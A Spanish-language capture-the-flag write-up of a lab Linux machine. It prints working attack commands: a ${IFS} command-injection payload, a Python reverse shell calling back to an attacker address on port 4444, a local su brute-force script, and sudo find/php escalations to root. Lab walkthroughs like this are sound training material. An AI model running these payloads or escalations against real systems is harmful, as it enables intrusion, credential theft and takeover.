
<img src="/budahacksecurity/uploads/md_images/hc/hc9.png" style="max-width:100%; border-radius:8px;">



## Descripción

Máquina Linux de dificultad difícil. La intrusión comienza enumerando un puerto HTTP donde se descubre una aplicación web oculta vulnerable a **Command Injection**, lo que nos permite obtener una reverse shell como `www-data`. Dentro del sistema encontramos una wordlist en el directorio de un usuario, la cual nos permite realizar fuerza bruta local y escalar hasta `e1i0t`. Usando un binario `find` con permisos `sudo` escalamos hasta `an0n1mat0`, donde encontramos un archivo con contraseñas parciales. Generamos una wordlist con `crunch` y usamos `hydra` para obtener la contraseña completa. Finalmente, escalamos a `root` aprovechando los permisos `sudo` sobre `php`.

---

## Cadena de Ataque

```
RCE (Command Injection)
        ↓
Reverse shell as www-data
        ↓
Wordlist at /home/e1i0t/documents/agenda_passwords.txt
        ↓
Local brute force with su → e1i0t:eliotelmejor
        ↓
sudo find -exec /bin/bash → shell as an0n1mat0
        ↓
/usr/local/bin/passwords_users.txt → partial password XXyanonymous
        ↓
crunch + hydra → full password for an0n1mat0
        ↓
sudo php -r 'system("/bin/bash -i")' → root
```

---
### Enumeración

Comenzamos la máquina con un escaneo de puertos:

```bash
scapot -t 172.17.0.2 -m top -b
```

- `-t` → dirección IP
- `-m` → modo de escaneo. `top` escanea los puertos más comunes
- `-b` → para solicitar versiones de servicios

Salida:

```
  ______           _______              __
 /      \         /       \            /  |
/$$$$$$  |  _______   ______  $$$$$$$  | ______   _$$ |_
$$ \__$$/  /       | /      \ $$ |__$$ |/      \ / $$   |
$$      \ /$$$$$$$/  $$$$$$  |$$    $$//$$$$$$  |$$$$$$/
 $$$$$$  |$$ |       /    $$ |$$$$$$$/ $$ |  $$ |  $$ | __
/  \__$$ |$$ \_____ /$$$$$$$ |$$ |     $$ \__$$ |  $$ |/  |
$$    $$/ $$       |$$    $$ |$$ |     $$    $$/   $$  $$/
 $$$$$$/   $$$$$$$/  $$$$$$$/ $$/       $$$$$$/     $$$$/


[+] Valid IP address -> 172.17.0.2
=== Scanning Top 90 ports ===

[*] Starting scan...
[*] Version detection enabled (-b)
[00:00:00] [████████████████████████████████████████████▓] 88/90 ports (0s)
[+] Port 22     | SSH             | SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.4

[+] Port 80     | HTTP            | Apache/2.4.58 (Ubuntu)

═══════════════════════════════════════════════════
 Scan completed | 2 open port(s)
═══════════════════════════════════════════════════
  ► 22     │ SSH             │ SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.4
  ► 80     │ HTTP            │ Apache/2.4.58 (Ubuntu)
═══════════════════════════════════════════════════
 Detected OS  │ Linux/Unix
═══════════════════════════════════════════════════
```

Observamos que hay 2 puertos abiertos en la máquina objetivo. Usamos los scripts `NSE` de nmap para enumerar con más detalle:

```bash
nmap -p22,80 -Pn -n -sSVC --min-rate 5000 172.17.0.2
```

Salida:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 05:48:9d:f6:29:e1:dd:c4:f6:18:87:ff:13:15:5a:80 (ECDSA)
|_  256 0a:3d:0d:c3:fe:4e:57:8a:de:1f:5f:3c:8e:92:e9:5b (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-title: HackMeDaddy - Ethical Hacking
|_http-server-header: Apache/2.4.58 (Ubuntu)
| http-robots.txt: 3 disallowed entries
|_/FLAG.txt /joomla/* /secret/
MAC Address: EE:47:A9:8E:35:02 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

No encontramos nada relevante por el momento.

**Enumeración del Puerto 80/HTTP**

Al visitar la aplicación web observamos que se trata de un entorno simulado para practicar ethical hacking.

<img src="/budahacksecurity/uploads/md_images/hc/hc.png" style="max-width:100%; border-radius:8px;">


Revisando el código fuente encontramos una secuencia de archivos:

```
command: 'cat README.txt', output: 'd05notfound exploit payload shell bruteforce vulnerability cipher zero-day phishing root port_scan firewall backdoor'
```

### Intrusión

Probando el archivo `d05notfound` nos encontramos con una aplicación web oculta con un panel de control donde podemos realizar comprobaciones de ping:

<img src="/budahacksecurity/uploads/md_images/hc/hc2.png" style="max-width:100%; border-radius:8px;">


Revisando el código fuente vemos que el ping se ejecutó exitosamente.

<img src="/budahacksecurity/uploads/md_images/hc/hc3.png" style="max-width:100%; border-radius:8px;">


Con este resultado podemos decir que el comando que se ejecuta internamente es `ping -c 4`. Dado que la entrada del usuario puede ejecutar comandos internos del sistema, vamos a probar command injection para obtener RCE. Para eso usaremos Burp Suite:

<img src="/budahacksecurity/uploads/md_images/hc/hc4.png" style="max-width:100%; border-radius:8px;">

```bash
127.0.0.1${IFS}|${IFS}cat${IFS}/etc/passwd
```

Observamos que obtenemos RCE, ejecución remota de código en el sistema. Vamos a obtener una reverse shell:

Configuramos un listener:

```bash
pwncat-cs -lp 4444
```

Lanzamos el payload y obtenemos nuestra shell en el sistema:

```python
172.17.0.1|python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.17.0.1",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'
```

Enumeramos los usuarios del sistema:

```bash
run enumerate.user
```

<img src="/budahacksecurity/uploads/md_images/hc/hc7.png" style="max-width:100%; border-radius:8px;">


En el directorio de `e1i0t` encontramos una nota que dice:

```
(remote) www-data@8138ec6f2da4:/home/e1i0t$ cat nota.txt
Reminder:

Delete my passwords from the agenda, I don't want to screw up with the boss again.

By e1i0t
```

Encontramos una wordlist con posibles contraseñas para `e1i0t`:

```
/home/e1i0t/documents/agenda.txt
```

Usaré mi script para realizar fuerza bruta local:

```bash
cat > /tmp/force.sh << 'EOF'
#!/bin/bash

host="127.0.0.1"
user="e1i0t"
dictionary="/home/e1i0t/documents/agenda.txt"
delay=0

trap "echo '[!] Aborted by user'; exit 1" SIGINT SIGTERM

echo "[*] Starting stealthy brute-force against $host"
echo "[*] User: $user"
echo "[*] Delay: ${delay}s between attempts"
echo ""

while IFS= read -r password; do
    result=$(su -c "whoami" "$user" <<< "$password" 2>/dev/null)

    if [ "$result" = "$user" ]; then
        echo "[+] PASSWORD FOUND: $password"
        exit 0
    else
        echo "[-] Failed: $password"
    fi

    sleep $delay

done < "$dictionary"

echo "[-] Wordlist exhausted with no results"
EOF
```

Contraseña encontrada:

```
[+] PASSWORD FOUND: eliotelmejor
```

Podemos observar que podemos ejecutar el comando `find` como el usuario `an0n1mat0` sin necesitar su contraseña. Obtenemos una shell como `an0n1mat0`:

```bash
sudo -u an0n1mat0 find / -maxdepth 1 -exec /bin/bash \;
```

Revisando el archivo `passwords_users.txt` encontramos las contraseñas de los 3 usuarios, pero la de `root` no funciona ya que se menciona que hay contraseñas desactualizadas, y la de `an0n1mat0` necesita ser completada:

```
an0n1mat0@8138ec6f2da4:/secret$ cat /usr/local/bin/passwords_users.txt

User passwords:

e1i0t:eliotelmejor
an0n1mat0:XXyanonymous
root:root

There are some outdated passwords, but I don't remember an0n1mat0's entire password, I know that where the two
```

Usaremos la herramienta `crunch` para crear una wordlist con las posibles contraseñas completas de `an0n1mat0`:

```bash
┌──(root㉿a9ccd9df1d27)-[/home/Desktop]
└─# crunch 12 12 abcdefghijklmnopqrstuvwxyz -o diccionario.txt -t @@yanonymous
Crunch will now generate the following amount of data: 8788 bytes
0 MB
0 GB
0 TB
0 PB
Crunch will now generate the following number of lines: 676
```

 usamos `hydra` para obtener la contraseña del usuario:

<img src="/budahacksecurity/uploads/md_images/hc/hc8.png" style="max-width:100%; border-radius:8px;">


#### Obteniendo root

Verificando si el usuario puede ejecutar algún servicio con `sudo` encontramos:

```
an0n1mat0@8138ec6f2da4:/secret$ sudo -l
[sudo] password for an0n1mat0:
Matching Defaults entries for an0n1mat0 on 8138ec6f2da4:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User an0n1mat0 may run the following commands on 8138ec6f2da4:
    (ALL : ALL) /bin/php
```

Puede ejecutar `php`, así que obtenemos una shell de root y completamos la máquina:

```bash
an0n1mat0@8138ec6f2da4:/secret$ sudo /bin/php -r 'system("/bin/bash -i");'
root@8138ec6f2da4:/secret# id
uid=0(root) gid=0(root) groups=0(root)
```